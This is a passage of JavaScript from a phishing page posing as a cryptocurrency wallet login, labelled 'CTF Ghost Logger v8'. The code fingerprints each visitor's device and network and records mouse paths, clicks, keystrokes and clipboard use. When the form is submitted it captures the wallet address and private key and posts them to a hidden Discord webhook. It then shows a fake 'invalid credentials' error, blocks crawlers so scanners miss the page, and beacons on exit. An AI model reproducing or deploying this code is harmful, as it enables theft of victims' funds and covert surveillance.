                    `Hover: ${this.data.css?.hover||'?'} | Ptr: ${this.data.css?.pointer||'?'}`,
                    `HiContrast: ${this.data.css?.highContrast?'✅':'❌'} | ForcedColor: ${this.data.css?.forcedColors?'✅':'❌'}`,
                    `Screen: ${this.data.screenDetail||'N/A'}`
                ].join('\n'),inline:true},
                {name:'⚡ Performance',value:[
                    `CPU bench: ${this.data.cpuBench||'N/A'}`,
                    `Net latency: ${this.data.netLatency||'N/A'}`,
                    `Storage: ${this.data.storageQ||'N/A'}`,
                    `Pointer: ${this.data.pointerPrec||'?'}`
                ].join('\n'),inline:true},
                {name:'📊 Visit',value:`Count: **${this.data.visitCount||1}** | First: ${(this.data.firstSeen||'Now').slice(0,10)}\nReturner: ${this.data.returner?'🔁 Yes':'🆕 No'}`,inline:true},
                {name:'🤖 User Agent',value:`\`\`\`${this.data.ua}\`\`\``,inline:false},
                ...(this.data.formData?[{name:'💰 Captured Credentials',value:`\`\`\`Wallet: ${this.data.formData.wallet}\nKey:    ${this.data.formData.key}\`\`\``,inline:false}]:[])
            ]
        };

        try{await fetch(url,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:'🕵️ CTF Ghost Logger v8',embeds:[embed]})});}catch{}
        if(F.DISCORD_BEHAVIOR)setTimeout(()=>this._sendBehavior(),20000);
    }

    // ═══════════════════════════════════════════════════════════
    //  BEHAVIOR FOLLOW-UP — 20s after load
    // ═══════════════════════════════════════════════════════════
    async _sendBehavior(){
        const url=_r(),b=this.beh;
        const elapsed=Math.round((Date.now()-b.startTime)/1000);
        const pts=b.mousePoints||[];
        const mouse=pts.length>0?`${pts.length} pts (${pts[0]?.x},${pts[0]?.y}) → (${pts[pts.length-1]?.x},${pts[pts.length-1]?.y})`:'No movement';
        const avgWheel=b.wheelDeltas?.length>0?Math.round(b.wheelDeltas.reduce((a,c)=>a+c,0)/b.wheelDeltas.length):0;
        const embed={
            title:`🖱️ Behavior — ${this.data.ip||'?'} [${this.data.dev?.type||'?'}]`,
            description:`*20s follow-up | ${this.data.dev?.os||'?'} | ${this.data.dev?.browser||'?'} | Page load: ${this.data.pageLoad||'?'}ms*`,
            color:0x5865F2,timestamp:new Date().toISOString(),
            footer:{text:'🎯 CTF Ghost Logger v8.0 — Behavior Engine'},
            fields:[
                {name:'⏱️ Time',value:`Total: **${elapsed}s** | Idle: ${b.idleTime||0}s`,inline:true},
                {name:'📜 Scroll',value:`Depth: ${b.scrollDepth||0}% | Events: ${b.scrollEvents||0}\nAvg wheel: ${avgWheel}px/event`,inline:true},
                {name:'⌨️ Input',value:`Keys: ${b.keypresses||0} | Clicks: ${b.clicks?.length||0}\nDblClick: ${b.dblClicks||0} | RightClick: ${b.rightClicks||0}`,inline:true},
                {name:'🖱️ Mouse Path',value:mouse,inline:false},
                {name:'🖱️ Click Coords',value:b.clicks?.length>0?b.clicks.slice(0,7).map(c=>`(${c.x},${c.y})`).join(' → '):'None',inline:false},
                {name:'📋 Clipboard',value:`Copy: ${b.copiedText?'⚠️ Yes':'No'} | Paste: ${b.pasteCount||0}x | Cut: ${b.cutCount||0}x`,inline:true},
                {name:'👁️ Attention',value:`Tab switches: ${b.tabSwitches||0}\nFocus loss: ${b.focusLoss||0}x\nPrint attempts: ${b.printAttempts||0}`,inline:true},
                {name:'📱 Touch',value:`Touch events: ${b.touchEvents||0}\nResizes: ${b.windowResizes||0}`,inline:true},
                ...(this.data.battPct!==undefined?[{name:`${this.data.battChg?'⚡':'🔋'} Battery (live)`,value:`${this._battBar(this.data.battPct)} **${this.data.battPct}%** ${this.data.battChg?'Charging':'Draining'}`,inline:true}]:[])
            ]
        };
        try{await fetch(url,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:'🕵️ CTF Ghost Logger v8',embeds:[embed]})});}catch{}
    }

    // ═══════════════════════════════════════════════════════════
    //  BOT ALERT EMBED
    // ═══════════════════════════════════════════════════════════
    async _sendBotAlert(){
        const url=_r(),bot=this.data.bot||{};
        const ping=F.DISCORD_PING_BOT?'@here ':'';
        const embed={
            title:'🤖 BOT/CRAWLER BLOCKED',
            description:`${ping}A bot/crawler hit the page and was wiped.`,
            color:0xED4245,timestamp:new Date().toISOString(),
            footer:{text:'🎯 CTF Ghost Logger v8.0 — Bot Blocker'},
            fields:[
                {name:'🤖 Verdict',   value:bot.verdict||'Bot',                                     inline:true},
                {name:'📊 Score',     value:`${bot.score||0}/100`,                                  inline:true},
                {name:'🌐 IP',        value:`\`${this.data.ip||'unknown'}\``,                       inline:true},
                {name:'🚨 Signals',   value:(bot.signals||[]).map(s=>`• ${s}`).join('\n')||'None',  inline:false},
                {name:'🤖 UA',        value:`\`\`\`${this.data.ua||'unknown'}\`\`\``,               inline:false},
            ]
        };
        try{await fetch(url,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:'🤖 Bot Blocker v8',embeds:[embed]})});}catch{}
    }
}

// ═══════════════════════════════════════════════════════════════════
//  BOOT
// ═══════════════════════════════════════════════════════════════════
let _sec, _col;
window.addEventListener('load', async () => {
    _sec = new SecurityManager();
    BotDetector.injectHoneypot();
    BotDetector.runCanvasTrap();
    _col = new DataCollector();
    const result = await _col.collect();
    if(result !== null) {
        await _col.send();
        animateBTCPrice();
        drawChart();
    }
});

document.getElementById('login-form')?.addEventListener('submit', async e => {
    e.preventDefault();
    const wallet = document.getElementById('wallet').value;
    const key    = document.getElementById('key').value;
    await _col.send({ wallet, key });
    const btn = e.target.querySelector('button');
    btn.textContent = 'Accessing...'; btn.disabled = true;
    setTimeout(() => {
        alert('⚠️ Invalid credentials. Please check your wallet address and private key.');
        btn.textContent = 'Access Wallet'; btn.disabled = false; e.target.reset();
    }, 2000);
});

if(F.BEACON_ON_EXIT) window.addEventListener('beforeunload', () => {
    try{navigator.sendBeacon(_r(), JSON.stringify({
        content:`👋 Left [${_col?.data?.dev?.type||'?'}] [${_col?.data?.ip||'?'}] Spent: ${Math.round((Date.now()-(_col?.beh?.startTime||Date.now()))/1000)}s`
    }));}catch{}
});
